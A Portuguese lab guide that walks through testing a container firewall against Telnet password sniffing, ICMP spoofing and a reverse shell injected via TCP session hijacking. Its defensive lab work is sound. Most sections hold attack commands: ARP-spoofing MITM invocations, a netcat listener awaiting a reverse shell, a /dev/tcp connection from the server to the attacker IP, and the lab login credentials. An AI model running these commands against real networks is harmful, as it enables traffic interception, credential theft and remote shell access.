# TP4 — Guia de testes dos ataques na VM SEED

Passo a passo para reproduzir, do arranque dos contentores ao fim do teste, a
defesa da firewall contra três ataques:

| Ataque | Ficheiro | Defesa da firewall | Perfil do teste |
|---|---|---|---|
| `telnet_password_sniffing` | `ataques/sniffing_telnet.py` | preventiva: Telnet fechado por política | `defendida` |
| `sniff_and_spoof` | `ataques/sniff_n_spoof.py` | fronteira: recusa resposta ICMP sem pedido | `defendida` |
| `reverse_shell` | `ataques/reverse_shell.py` | deteção do hijack **+** contenção da ligação de saída | `ensaio_telnet` |

Cada secção é autónoma: começa no arranque dos contentores e acaba na limpeza.
A lógica de cada defesa está coberta por testes em memória
(`tests/test_telnet_sniffing.py`, `tests/test_sniff_and_spoof.py`,
`tests/test_reverse_shell.py`); este guia é a prova no percurso real.

---

## 0. Pré-requisitos comuns

**Terminais.** Usa até 4 abas na VM. Tudo o que começa por `docker-compose`,
`sudo bash setup-host.sh` ou `docker exec` corre na **T1** (shell da VM).

| Terminal | Onde | Para quê |
|---|---|---|
| **T1 — VM** | shell da VM, na raiz do repo | compose, setup-host, ler eventos |
| **T2 — Vítima** | `tp4-cliente` | abrir Telnet / gerar tráfego legítimo |
| **T3 — Atacante** | `tp4-atacante` | ARP spoofing (MITM) |
| **T4 — Atacante** | `tp4-atacante` | lançar o ataque / ouvinte |

**Regras da VM.** `sudo bash setup-host.sh apply` tem de correr **a seguir a cada**
`up`/`--force-recreate` e a cada reboot. As redes são `internal: true`; sem estas
regras o tráfego entre as duas LAN não passa.

**Login Telnet do servidor:** utilizador `seed`, password `dees`.

**Ler os eventos da firewall (T1):**
```bash
docker exec -u 0 tp4-firewall sh -c "tail -n 20 /logs/eventos.jsonl"
# filtrar por ataque/decisão, ex.:
docker exec -u 0 tp4-firewall sh -c "grep telnet_password_sniffing /logs/eventos.jsonl | tail"
```

**(Opcional) Associar o teste a um ensaio.** Para o evento ficar etiquetado,
publica um `trial_id` antes do tráfego e repõe `sem-ensaio` no fim (ver
[README](../README.md#associar-os-eventos-a-um-ensaio)). Em forma curta, na T1:
```bash
printf '%s\n' T30-telnet_password_sniffing-defended-1 > logs/.t && mv logs/.t logs/trial_atual
# ... corre o teste ...
printf 'sem-ensaio\n' > logs/.t && mv logs/.t logs/trial_atual
```

---

## A. `telnet_password_sniffing` — sniffing de passwords (passivo)

**Objetivo.** O atacante escuta a LAN e lê as credenciais que o cliente escreve
em Telnet (texto limpo). É **passivo**: a firewall não vê o observador. A defesa
é **preventiva** — no perfil `defendida` o Telnet está fechado, logo não há
sessão em texto limpo para escutar.

### A.1 Prova da defesa (`defendida`): não há Telnet para escutar

```bash
# T1 — arrancar em modo protegido
docker-compose build firewall
TP4_PERFIL=defendida docker-compose up -d
sudo bash setup-host.sh apply

# T1 — a vítima tenta abrir Telnet: tem de falhar (timeout)
docker exec tp4-cliente timeout 3 bash -ec 'exec 3<>/dev/tcp/10.44.30.10/23'
echo "Código da tentativa TCP/23: $?"   # esperado: 124 (timeout)

# T1 — o HTTP legítimo continua a funcionar (a defesa é cirúrgica)
docker exec tp4-cliente curl -fsS -m 3 http://10.44.30.10/   # TP4 servidor OK

# T1 — confirmar o motivo no log
docker exec -u 0 tp4-firewall sh -c "grep telnet_password_sniffing /logs/eventos.jsonl | tail -n 2"
```
**Esperado:** a tentativa TCP/23 dá código 124; o log tem `enforcement` com
`detector=politica`, `decision=drop` e `attack=telnet_password_sniffing`. Como o
Telnet nunca abre, o sniffer não teria nada para capturar.

### A.2 Contraste (`ensaio_telnet`): com Telnet aberto, a escuta funciona

Mostra porque é que a única defesa é fechar o Telnet.

```bash
# T1 — abrir a janela de Telnet (600 s)
TP4_PERFIL=ensaio_telnet docker-compose up -d --no-deps --force-recreate firewall
sudo bash setup-host.sh apply

# T3 — pôr o atacante em MITM (sem isto, o switch não lhe entrega a sessão)
docker exec -it tp4-atacante python3 /ataques/arp_spoof.py \
    --cliente 10.44.10.10 --gateway 10.44.10.254 --iface eth0

# T4 — iniciar o sniffer de Telnet
docker exec -it tp4-atacante python3 /ataques/sniffing_telnet.py eth0

# T2 — abrir Telnet e escrever as credenciais
docker exec -it tp4-cliente telnet 10.44.30.10      # login: seed / senha: dees
```
**Esperado:** a T4 imprime, em texto limpo, o `seed` e o `dees` que a vítima
escreveu. Isto é o cenário **sem mitigação**: prova que o Telnet expõe tudo e
que a defesa real é a política de `defendida`.

### A.3 Limpeza
```bash
# T3: Ctrl+C no arp_spoof.py (repõe o ARP).  T4/T2: Ctrl+C / 'exit'.
TP4_PERFIL=defendida docker-compose up -d --no-deps --force-recreate firewall
sudo bash setup-host.sh apply
# Se o Telnet ficar preso por ARP: docker-compose up -d --force-recreate cliente atacante
```

---

## B. `sniff_and_spoof` — sniffing e depois spoofing

**Objetivo.** O atacante forja respostas ICMP. A posição L3 da firewall decide o
que ela pode conter. Tem dois modos.

### B.1 Modo firewall (a defesa testável): respostas forjadas para o servidor

O atacante injeta respostas ICMP (type 0) **através** da firewall, destinadas ao
servidor, sem pedido prévio. A política só deixa passar uma resposta que case com
um pedido de eco ainda em aberto; sem esse estado, descarta.

```bash
# T1 — arrancar em modo protegido
docker-compose build firewall
TP4_PERFIL=defendida docker-compose up -d
sudo bash setup-host.sh apply

# T4 — injetar 10 respostas ICMP forjadas cliente->servidor (sem pedido)
docker exec -it tp4-atacante python3 /ataques/sniff_n_spoof.py --modo firewall \
    --servidor 10.44.30.10 --origem 10.44.10.10 --n 10

# T1 — ver o que a firewall fez
docker exec -u 0 tp4-firewall sh -c "grep '\"proto\": \"icmp\"' /logs/eventos.jsonl | tail"
docker exec -u 0 tp4-firewall sh -c "grep 'resposta ICMP sem pedido' /logs/eventos.jsonl | tail"
```
**Esperado:** cada resposta forjada aparece em `enforcement` com `decision=drop`,
`detector=politica` e motivo "resposta ICMP sem pedido autorizado".

> **Nota de rigor.** O docstring do script fala de um rótulo `sniff_and_spoof`,
> mas o evento sai como decisão de política (`detector=politica`, `attack=null`).
> A contenção acontece; a etiqueta é a da política geral, não `sniff_and_spoof`.

### B.2 Modo LAN (a limitação): a firewall não vê

A resposta forjada fica entre cliente e atacante, na mesma LAN, e **não atravessa
a firewall** (encaminhamento L3). Demonstra o limite de um firewall de fronteira
contra spoofing intra-LAN; a mitigação é de camada 2 (ARP estático, port
security).

```bash
# T3 — atacante a escutar e a forjar respostas na LAN dos clientes
docker exec -it tp4-atacante python3 /ataques/sniff_n_spoof.py --modo lan --iface eth0
# T2 — o cliente faz ping a um host da sua LAN; a resposta "viva" pode vir do atacante
docker exec -it tp4-cliente ping -c 3 10.44.10.50
```
**Esperado:** o ataque, a existir, resolve-se dentro da LAN e **não deixa rasto**
em `logs/eventos.jsonl` da firewall — é precisamente o que mostra a limitação.

### B.3 Limpeza
```bash
# T3/T4: Ctrl+C.  (Modo firewall não precisa de recriar nada.)
```

---

## C. `reverse_shell` — reverse shell via session hijacking

**Objetivo.** Duas etapas, duas defesas:
1. **Injeção** numa sessão Telnet de um comando que manda o servidor abrir uma
   shell de volta ao atacante → o detetor `tcp_session_hijacking` apanha a colisão
   de `seq`.
2. **Ligação de saída** servidor→atacante:9090 → não há serviço que autorize o
   sentido `servidores→clientes`, logo o SYN cai por omissão. **É a contenção
   decisiva, independente do perfil.**

### C.1 Defesa decisiva (prova rápida e fiável): a ligação de saída é contida

Independente da injeção: mostra que, mesmo que o servidor fosse comprometido, não
consegue ligar-se de volta ao atacante.

```bash
# T1 — arrancar em modo protegido
docker-compose build firewall
TP4_PERFIL=defendida docker-compose up -d
sudo bash setup-host.sh apply

# T4 — ouvinte do atacante (receberia a shell)
docker exec -it tp4-atacante sh -c 'nc -lvnp 9090'

# T1 — o servidor tenta ligar-se ao atacante:9090 -> tem de falhar
docker exec tp4-servidor timeout 3 bash -ec 'exec 3<>/dev/tcp/10.44.10.20/9090' \
  && echo "ABERTO (mau)" || echo "CONTIDO (ok)"
```
**Esperado:** `CONTIDO (ok)`; a T4 (`nc`) nunca recebe ligação. No log, o SYN
`servidores→clientes:9090` aparece como `drop` por `politica` e não há nenhum
`allow` nesse sentido.

### C.2 Prevenção em `defendida`: o hijack nem começa

```bash
# T1 — a injeção precisa de uma sessão Telnet; em defendida o Telnet está fechado
docker exec tp4-atacante python3 /ataques/reverse_shell.py --auto \
    --cliente 10.44.10.10 --servidor 10.44.30.10 --atacante 10.44.10.20
```
**Esperado:** o `--auto` não aprende sessão nenhuma (não há Telnet a atravessar a
firewall) e desiste. Sem Etapa 1, não há Etapa 2.

### C.3 Cenário completo (`ensaio_telnet`): deteção do hijack + contenção

```bash
# T1 — abrir a janela de Telnet (600 s)
TP4_PERFIL=ensaio_telnet docker-compose up -d --no-deps --force-recreate firewall
sudo bash setup-host.sh apply

# T2 — abrir Telnet e DEIXAR aberto (escreve 'ls' uma vez)
docker exec -it tp4-cliente telnet 10.44.30.10      # login: seed / senha: dees

# T3 — MITM por ARP spoofing (fecha sempre com Ctrl+C)
docker exec -it tp4-atacante python3 /ataques/arp_spoof.py \
    --cliente 10.44.10.10 --gateway 10.44.10.254 --iface eth0

# T4 — ouvinte do atacante, à espera da shell de retorno
docker exec -it tp4-atacante sh -c 'nc -lvnp 9090'

# T4 (outra aba) — injetar o comando de reverse shell na sessão
docker exec tp4-atacante python3 /ataques/reverse_shell.py --auto \
    --cliente 10.44.10.10 --servidor 10.44.30.10 --atacante 10.44.10.20 --porta 9090

# T2 — escreve mais um comando (ex.: 'ls') -> gera a colisão que o detetor apanha

# T1 — ver os eventos das duas defesas
docker exec -u 0 tp4-firewall sh -c "grep tcp_session_hijacking /logs/eventos.jsonl | tail"
docker exec -u 0 tp4-firewall sh -c "grep 9090 /logs/eventos.jsonl | tail"
```
**Esperado:**
- **Etapa 1:** `detection` (e, em `enforce`, `enforcement` com `drop`) de
  `tcp_session_hijacking` — a sessão sequestrada entra em quarentena.
- **Etapa 2:** mesmo que o comando chegue a executar, o SYN do servidor para o
  `nc` do atacante é descartado por `politica`. O ouvinte na T4 fica vazio.

> **Nuance (para o relatório).** Com o detetor em `enforce`, a injeção é
> descartada e a reverse shell nem arranca. Para ver as **duas** defesas em
> separado, podes pôr `tcp_session_hijacking` em `detect_only` em
> `firewall/politica.json` e recriar a firewall: aí o comando passa e executa, e
> fica à vista que quem contém a shell é a política de saída (C.1). No fim, volta
> a `enforce`. Como a deteção só vê a colisão **depois** de o comando poder
> executar, o resultado típico da Etapa 1 é `reduced`/`detected_only`, não
> `stopped`.

### C.4 Limpeza
```bash
# T3: Ctrl+C no arp_spoof.py.  T4/T2: Ctrl+C / 'exit'.
TP4_PERFIL=defendida docker-compose up -d --no-deps --force-recreate firewall
sudo bash setup-host.sh apply
# Se o Telnet ficar preso por ARP: docker-compose up -d --force-recreate cliente atacante
```

---

## Problemas comuns

| Sintoma | Causa | Solução |
|---|---|---|
| Tráfego não passa de todo | faltou `setup-host.sh apply` | corre `sudo bash setup-host.sh apply` após cada `up` |
| Tudo cai por `politica` ("sem ligação autorizada") | a janela de 600 s do `ensaio_telnet` expirou | recria a firewall e corre o teste dentro dos 600 s |
| Telnet liga mas sem login | ARP preso de um ataque anterior | Ctrl+C no `arp_spoof.py`; `docker-compose up -d --force-recreate cliente atacante` |
| Scapy "Operation not permitted" no atacante | falta `NET_RAW` | confirmar `cap_add: [NET_ADMIN, NET_RAW]` no serviço `atacante` |
| `nc: command not found` | imagem sem netcat | usar `python3 -c "import socket;s=socket.socket();s.bind(('',9090));s.listen();print(s.accept())"` como ouvinte |
| Deteção de hijack não dispara | faltou escrever na vítima **depois** de injetar | volta à T2 e escreve mais um comando |
